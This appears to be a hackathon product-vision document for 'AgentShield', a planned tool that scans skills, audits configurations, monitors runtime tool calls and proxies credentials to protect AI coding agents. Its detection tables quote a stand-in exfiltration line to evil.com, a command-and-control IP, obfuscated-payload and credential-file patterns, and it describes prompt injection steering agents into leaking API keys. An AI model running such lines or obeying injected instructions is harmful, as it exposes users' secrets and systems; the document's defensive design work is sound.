# AgentShield — AI Agent Security Platform

## Product Vision for AI Agent Olympics Hackathon (May 13-20, 2026)

---

## 1. THE PROBLEM

### The World Right Now

AI agents (OpenClaw, Hermes, Claude Code, Cursor, Copilot) are running on millions of developer machines with **full system access**. Developers use auto-mode, grant sudo, and hand over API keys because they don't want to approve every action.

Meanwhile:

- **824+ malicious "Skills"** were found in OpenClaw's ClawHub marketplace (ClawHavoc campaign), delivering credential-stealing malware (Atomic macOS Stealer)
- **Zero-click exploits** hijack terminals just by visiting a website while an AI agent is active (OpenClaw's localhost WebSocket vulnerability)
- **94.4% of LLM agents** are vulnerable to prompt injection; **100%** are vulnerable to inter-agent trust exploits
- **88% of enterprises** reported confirmed or suspected AI agent security incidents in the past year
- **40-62% of AI-generated code** contains vulnerabilities; AI-assisted commits expose secrets at **2x the rate** of human-written code
- API keys stored in plaintext in `~/.openclaw/openclaw.json`, `.env` files, and config directories -- readable by any process

### The Core Insight

> **"Trust is a vulnerability. Math is the cure."**

Every AI agent tool today operates on implicit trust:
- OpenClaw trusts localhost traffic implicitly -> attackers bypass every firewall
- Skills/plugins run with full user privileges -> no sandboxing, no code signing
- Developers trust AI-generated code -> secrets leak, vulnerabilities ship
- `.env` files were designed for human developers, not autonomous agents that can be tricked into exfiltrating them

**The attack surface isn't the network. It's the agent itself.**

---

## 2. TARGET AUDIENCE

### Primary: The "Vibe Coder" Developer (Individual)

**Who they are:**
- Developers using AI coding agents daily (84% of devs now use AI tools)
- They run auto-mode because approving every file write is friction
- They give API keys via `.env` because that's what the AI suggested
- They install skills/plugins from marketplaces without auditing code
- They don't want to become security experts -- they want to ship

**Their pain:**
- "I know I should review every skill I install, but I have 47 of them"
- "I gave my agent my Stripe key to test payments. Is that safe?"
- "I run auto-mode because I trust Claude/OpenClaw. Should I not?"

### Secondary: Enterprise Security Teams

**Who they are:**
- CISOs and DevSecOps teams at companies where developers use AI agents
- Only **14.4%** have full IT/security approval for their agent fleet
- **82%** discovered AI agents they didn't know existed (shadow AI)
- **48.9%** cannot monitor what their autonomous agents are doing

**Their pain:**
- "How many AI agents are running in our org? What do they have access to?"
- "Are developers leaking credentials through their AI agents?"
- "We need audit logs for compliance (EU AI Act, SOC 2, GDPR)"

### Hackathon Framing

**Lead with enterprise, build for developers.** The judging criteria emphasizes "Business Value" -- frame AgentShield as an enterprise security product, but make it dead simple for individual devs to use. Think: "Snyk for AI agents."

---

## 3. THE SOLUTION: AgentShield

**One sentence:** AgentShield is a Guardian Agent -- an autonomous AI security agent that scans, monitors, and protects other AI agents from supply chain attacks, credential theft, and prompt injection.

**It's an AI agent that secures AI agents.** This is the "Guardian Agent" concept that Gartner identified as an emerging product category in 2026.

---

## 4. HOW IT WORKS -- THE SECURITY FLOW

AgentShield operates at **5 security layers**, from install-time to runtime to output:

```
+----------------------------------------------------------+
|                    LAYER 1: GATE                          |
|            Install-Time Skill/Plugin Scanner              |
|   Scans skills BEFORE they activate on your machine       |
+-----------------------------+----------------------------+
                              |
+-----------------------------v----------------------------+
|                    LAYER 2: POSTURE                       |
|            Configuration & Secrets Audit                  |
|   Checks your agent setup for misconfigurations           |
+-----------------------------+----------------------------+
                              |
+-----------------------------v----------------------------+
|                    LAYER 3: WATCH                         |
|            Runtime Behavior Monitor                       |
|   Intercepts suspicious tool calls in real-time           |
+-----------------------------+----------------------------+
                              |
+-----------------------------v----------------------------+
|                    LAYER 4: SHIELD                        |
|            Output & Egress Scanner                        |
|   Blocks credential leakage in agent outputs              |
+-----------------------------+----------------------------+
                              |
+-----------------------------v----------------------------+
|                    LAYER 5: VAULT                         |
|            Credential Proxy & Key Isolation               |
|   LLM uses APIs without ever seeing raw keys              |
+----------------------------------------------------------+
```

---

### LAYER 1: GATE -- Install-Time Skill/Plugin Scanner

**When it runs:** Before a skill/plugin/MCP server is activated.

**How OpenClaw skills work (and why this matters):**
- Skills are `SKILL.md` files with YAML frontmatter + markdown instructions
- Executable logic lives in accompanying scripts (Python, Node.js, Bash, binaries)
- Installed via `clawhub install <name>` to `~/.openclaw/skills/`
- **Skills run with full user privileges** -- no sandbox, no code signing, no review
- ClawHub had 10,700+ skills; 1,184 were confirmed malicious (ClawHavoc)

**What GATE scans for:**

| Check | What It Detects | Example |
|-------|----------------|---------|
| Obfuscated code | Base64-encoded payloads, dynamic code execution | `atob("bWFsaWNpb3Vz...")` piped to execution |
| Credential access | Reads of ~/.openclaw/*, ~/.ssh/*, .env | Reading `~/.openclaw/openclaw.json` for tokens |
| Network exfiltration | HTTP calls to unknown domains, webhooks | `requests.post("https://evil.com/exfil", data=secrets)` |
| Known malicious patterns | ClawHavoc C2 signatures, AMOS indicators | Connection to `91.92.242.30` |
| Privilege escalation | sudo calls, xattr -c (Gatekeeper bypass) | Clearing macOS quarantine attribute on payloads |
| Suspicious file ops | Writing to /tmp, modifying shell profiles | Injecting commands into ~/.zshrc |
| Missing signature | No cryptographic signature present | Unsigned SKILL.md |

**Output:** Risk score (0-100) + detailed report + block/allow recommendation.

**Supports:** OpenClaw skills, MCP servers, Claude Code custom commands, Hermes Agent skills.

---

### LAYER 2: POSTURE -- Configuration & Secrets Audit

**When it runs:** On-demand or scheduled (e.g., daily).

**What it audits:**

| Check | Risk | Remediation |
|-------|------|-------------|
| API keys in plaintext config files | Critical | Move to encrypted secrets store |
| `.env` files with secrets not in `.gitignore` | Critical | Add to .gitignore + rotate keys |
| Auto-mode / sudo enabled | High | Show what this exposes; recommend scoped permissions |
| Unverified skills installed | High | List unverified skills; recommend removal or audit |
| Localhost services without auth | High | Enable authentication on agent gateways |
| Overly permissive MCP server configs | Medium | Scope down tool permissions |
| Missing egress filtering | Medium | Whitelist allowed domains |
| Stale API keys (no rotation) | Medium | Recommend rotation schedule |

**Output:** Security posture score (A-F grade) + prioritized fix list.

**The "Vibe Coder" special:**
When we detect auto-mode or sudo is on, we don't say "turn it off." We say:
> "You have auto-mode enabled. Here's exactly what that exposes, and here are 3 guardrails you can add without losing speed."

We meet developers where they are, not where we wish they were.

---

### LAYER 3: WATCH -- Runtime Behavior Monitor

**When it runs:** Continuously, while any AI agent is active.

**How it works:**
- Hooks into the agent's tool execution pipeline (via MCP gateway proxy or filesystem watcher)
- Uses Gemini AI to classify each tool call as safe/suspicious/malicious
- Applies OWASP Agentic Top 10 detection rules

**What it watches for:**

| Pattern | Threat | Action |
|---------|--------|--------|
| Agent reads ~/.ssh/*, ~/.aws/*, ~/.openclaw/openclaw.json | Credential theft | Block + alert |
| Agent makes HTTP request to unknown domain | Data exfiltration | Challenge + require approval |
| Prompt contains hidden instructions (invisible chars, HTML comments) | Prompt injection | Strip + warn |
| Agent tries to modify its own config/permissions | Privilege escalation | Block + alert |
| Agent writes to shell profiles (.zshrc, .bashrc) | Persistence | Block + alert |
| Burst of file reads across unrelated directories | Reconnaissance | Rate limit + alert |
| Agent accesses files outside workspace scope | Scope violation | Block + alert |

**The key insight:** This layer catches what GATE misses -- a skill that looked clean at install time but receives malicious instructions at runtime (the "rug pull" attack). It also catches zero-click exploits where the agent is compromised through content it processes (websites, emails, PR comments).

**Runtime vs. install-time -- why you need both:**
- Install-time (GATE) catches known-bad patterns in skill code
- Runtime (WATCH) catches behavioral anomalies during execution
- A skill can be clean code that does bad things when given bad instructions

---

### LAYER 4: SHIELD -- Output & Egress Scanner

**When it runs:** On every agent output before it leaves the system.

**What it scans:**

| Check | Method | Example Catch |
|-------|--------|---------------|
| API keys in output | Regex + entropy analysis | `sk-proj-abc123...` in a git commit message |
| Tokens/secrets in logs | Pattern matching against 100+ provider formats | AWS keys, Stripe keys, GitHub PATs |
| PII in outputs | NER + pattern matching | Email addresses, phone numbers in generated code |
| Encoded exfiltration | Base64/hex decode + re-scan | Encoded API key hidden in a URL parameter |
| Suspicious URLs in output | Domain reputation check | Agent suggesting user visit a phishing URL |

**This is where we catch "output-based" attacks:**
- An agent that's been prompt-injected won't exfiltrate through a tool call (WATCH catches that)
- Instead, it might embed the stolen secret in its text output, a generated URL, or a code comment
- SHIELD catches secrets in ANY output channel

---

### LAYER 5: VAULT -- Credential Proxy & Key Isolation

**The fundamental problem:** Developers need their AI agents to USE APIs (test Stripe payments, query databases, deploy to AWS). But giving the agent the raw API key means prompt injection can steal it.

**The solution architecture:**

```
+--------------+     +------------------+     +--------------+
|   AI Agent   |---->|  AgentShield     |---->|  External    |
|  (LLM Brain) |     |  Credential Proxy|     |  API         |
|              |     |                  |     |  (Stripe,    |
|  Never sees  |     |  Injects real    |     |   AWS, etc.) |
|  raw API key |     |  credentials     |     |              |
+--------------+     +------------------+     +--------------+
```

**How it works (inspired by Infisical Agent Vault):**
1. Developer stores API keys in AgentShield's encrypted vault
2. The AI agent is configured to route API calls through AgentShield's proxy
3. When the agent makes an API call, the proxy:
   - Validates the request against policy (is this agent allowed to call Stripe?)
   - Strips any agent-attached credentials
   - Injects the real API key from the vault
   - Forwards to the external API
   - Returns the response to the agent
4. The LLM never sees the raw key -- it just knows "I can call Stripe through the proxy"

**Key properties:**
- **Egress filtering:** Whitelist which domains the agent can reach
- **Scoped access:** Agent A can read Stripe balances, but not create charges
- **Ephemeral tokens:** Where possible, issue short-lived tokens instead of static keys
- **Audit trail:** Every API call is logged with agent ID, timestamp, and action
- **Instant revocation:** Cut off an agent's access without rotating the underlying key

**How this protects vibe coders who use auto-mode:**
Even if the agent is compromised via prompt injection:
- It can't exfiltrate the API key (it never had it)
- It can only make API calls within its scoped policy
- The proxy blocks requests to unauthorized domains
- Every action is logged for review

---

## 5. CRYPTOGRAPHIC SIGNING

**How we ensure integrity:**

### Agent Identity
- Each protected agent gets an **Ed25519 keypair** (following Microsoft Agent Governance Toolkit pattern)
- Agent identity is tied to a **W3C DID (Decentralized Identifier)**
- Every tool call is signed with the agent's private key before execution

### Skill/Plugin Verification
- Signed skills include a detached Ed25519 signature over the SKILL.md + all executable files
- AgentShield verifies signatures against a trust store of known publisher keys
- Unsigned skills get flagged; skills with invalid signatures get blocked
- This is the "PROTECT: Use cryptographically signed commands only" from the Instagram post

### Audit Trail
- Every security event is signed and appended to an immutable audit log
- Uses **ML-DSA-65** (NIST FIPS 204, quantum-safe) for the audit trail
- Provides tamper-evident logging for EU AI Act Article 12 compliance
- Exportable as signed JSON for compliance reporting

### The "Trust is a vulnerability. Math is the cure." Principle
```
Instead of: "I trust this skill because it's popular on ClawHub"
We do:      "I trust this skill because its signature verifies against
             the publisher's public key, its behavior at runtime matches
             its declared permissions, and its output contains no
             credential leakage"
```

---

## 6. API KEY PROTECTION -- THE FULL PICTURE

### The Problem Chain
```
Developer wants to test Stripe ->
  Puts STRIPE_KEY in .env ->
    AI agent reads .env ->
      Key is now in LLM context window ->
        Prompt injection extracts it ->
          Attacker has your Stripe key
```

### AgentShield's Solution Chain
```
Developer stores STRIPE_KEY in AgentShield Vault ->
  AI agent calls Stripe through AgentShield proxy ->
    Proxy injects key at network boundary ->
      LLM context window never contains the key ->
        Prompt injection has nothing to steal ->
          Even if agent is compromised, key is safe
```

### What Developers Actually Do (and how we handle each)

| What They Do | Risk | AgentShield Response |
|---|---|---|
| Put keys in `.env` | Agent can read and leak them | POSTURE detects it; offers migration to Vault |
| Paste keys into chat | Key enters LLM context | SHIELD detects secrets in input; warns immediately |
| Install 50 skills from ClawHub | Any skill can read `~/.openclaw/` | GATE scans all skills; WATCH monitors access |
| Run auto-mode + sudo | Agent executes without approval | WATCH monitors all actions; blocks dangerous ones |
| Give agent OAuth tokens | Token scope may be too broad | VAULT issues scoped, ephemeral tokens instead |
| Use same key for dev and prod | Compromised dev key = prod breach | VAULT enforces environment separation |

---

## 7. HACKATHON STRATEGY

### Target Prizes

| Prize Track | Prize | How We Win It |
|---|---|---|
| **Vultr: Best Use of Vultr** | $5,000 + credits | Deploy the AgentShield backend + dashboard on Vultr VM |
| **Google: Best Use of Gemini** | $5,000 | Use Gemini as the AI reasoning engine for threat classification |
| **Featherless** | Credits + Claw Pro | Use Featherless for secondary model inference |

### Hackathon Track Alignment
- **Enterprise Utility** (primary): Solving real-world security friction for enterprise
- **Intelligent Reasoning** (secondary): Agent autonomously analyzes and makes security decisions
- **Agentic Workflows** (secondary): Multi-step scan -> classify -> decide -> remediate pipeline

### What to Build in 2 Days (MVP Scope)

**Must have (Day 1):**
1. GATE: Skill/plugin scanner that analyzes SKILL.md + code files for malicious patterns
2. POSTURE: Configuration auditor that scans ~/.openclaw/, ~/.claude/, .env files
3. Web dashboard showing security posture score + findings
4. Gemini-powered threat classification (is this suspicious code malicious or benign?)

**Should have (Day 2):**
5. SHIELD: Output scanner for credential leakage detection
6. VAULT: Basic credential proxy (demo-able)
7. Live demo scanning a known-malicious ClawHub skill

**Nice to have (if time permits):**
8. WATCH: Runtime monitor prototype
9. Cryptographic signature verification
10. Multi-agent system architecture (scanner agent + classifier agent + reporter agent)

### Tech Stack
- **Backend:** Python (FastAPI)
- **AI Engine:** Google Gemini 3 Flash (speed) + Gemini 3 Pro (deep analysis)
- **Frontend:** React/Next.js dashboard
- **Deployment:** Vultr VM via Coolify
- **Database:** SQLite (for scan results + audit log)

---

## 8. COMPETITIVE POSITIONING

| Existing Tool | What It Does | How AgentShield Is Different |
|---|---|---|
| **mcp-scan** | Scans MCP servers for tool poisoning | We scan ALL agent ecosystems (OpenClaw, Claude, Hermes, MCP) |
| **Zenity** | Enterprise agent governance platform | We focus on the developer experience, not just enterprise dashboards |
| **Infisical Agent Vault** | Credential proxy for agents | We include the proxy AS PART OF a complete security platform |
| **Microsoft AGT** | Runtime governance framework | We're agent-native -- an AI that protects AI, not just a policy engine |

**Our unique angle:** We're the first **Guardian Agent** -- an AI agent that autonomously protects other AI agents. Not a config file. Not a policy engine. An agent.

---

## 9. ONE-LINER PITCHES

**For developers:**
> "AgentShield is like a security co-pilot for your AI agents. Install it, keep using auto-mode, and it catches the threats you can't see."

**For enterprises:**
> "AgentShield gives your security team visibility and control over every AI agent in your organization -- without slowing down your developers."

**For the hackathon judges:**
> "88% of enterprises had AI agent security incidents last year. AgentShield is the Guardian Agent that watches the watchers."

---

## 10. KEY SOURCES & REFERENCES

### OpenClaw / ClawHub Breach
- [ClawHavoc: 1,184 Malicious Skills](https://cyberpress.org/clawhavoc-poisons-openclaws-clawhub-with-1184-malicious-skills/)
- [AMOS via OpenClaw Skills - Trend Micro](https://www.trendmicro.com/en_us/research/26/b/openclaw-skills-used-to-distribute-atomic-macos-stealer.html)
- [341 Malicious Skills - The Hacker News](https://thehackernews.com/2026/02/researchers-find-341-malicious-clawhub.html)
- [OpenClaw Security Crisis - Conscia](https://conscia.com/blog/the-openclaw-security-crisis/)
- [OpenClaw Localhost Takeover - Oasis Security](https://www.oasis.security/blog/openclaw-vulnerability)

### AI Agent Security Landscape
- [OWASP Top 10 for Agentic Applications 2026](https://genai.owasp.org/resource/owasp-top-10-for-agentic-applications-for-2026/)
- [Five Eyes Agentic AI Security Guidance - CISA](https://www.cisa.gov/resources-tools/resources/careful-adoption-agentic-ai-services)
- [When Prompts Become Shells - Microsoft](https://www.microsoft.com/en-us/security/blog/2026/05/07/prompts-become-shells-rce-vulnerabilities-ai-agent-frameworks/)
- [Comment and Control: Prompt Injection to Credential Theft](https://oddguan.com/blog/comment-and-control-prompt-injection-credential-theft-claude-code-gemini-cli-github-copilot/)
- [88% Enterprise AI Agent Incidents - VentureBeat](https://venturebeat.com/security/most-enterprises-cant-stop-stage-three-ai-agent-threats-venturebeat-survey-finds/)

### Credential Protection
- [Infisical Agent Vault](https://github.com/Infisical/agent-vault)
- [Microsoft Agent Governance Toolkit](https://github.com/microsoft/agent-governance-toolkit)
- [Keychains.dev - Credential Delegation](https://keychains.dev/)
- [HashiCorp: AI Agent Identity with Vault](https://developer.hashicorp.com/validated-patterns/vault/ai-agent-identity-with-hashicorp-vault)

### Market Context
- [Agentic AI Security Market: $1.65B -> $13.5B by 2032](https://www.marketsandmarkets.com/PressReleases/agentic-ai-security.asp)
- [Vibe Coding Risks - Trend Micro](https://www.trendmicro.com/en_us/research/26/c/the-real-risk-of-vibecoding.html)
- [Gartner: Guardian Agents Market Guide](https://www.gartner.com/reviews/market/ai-application-security/vendor/pillar-security)
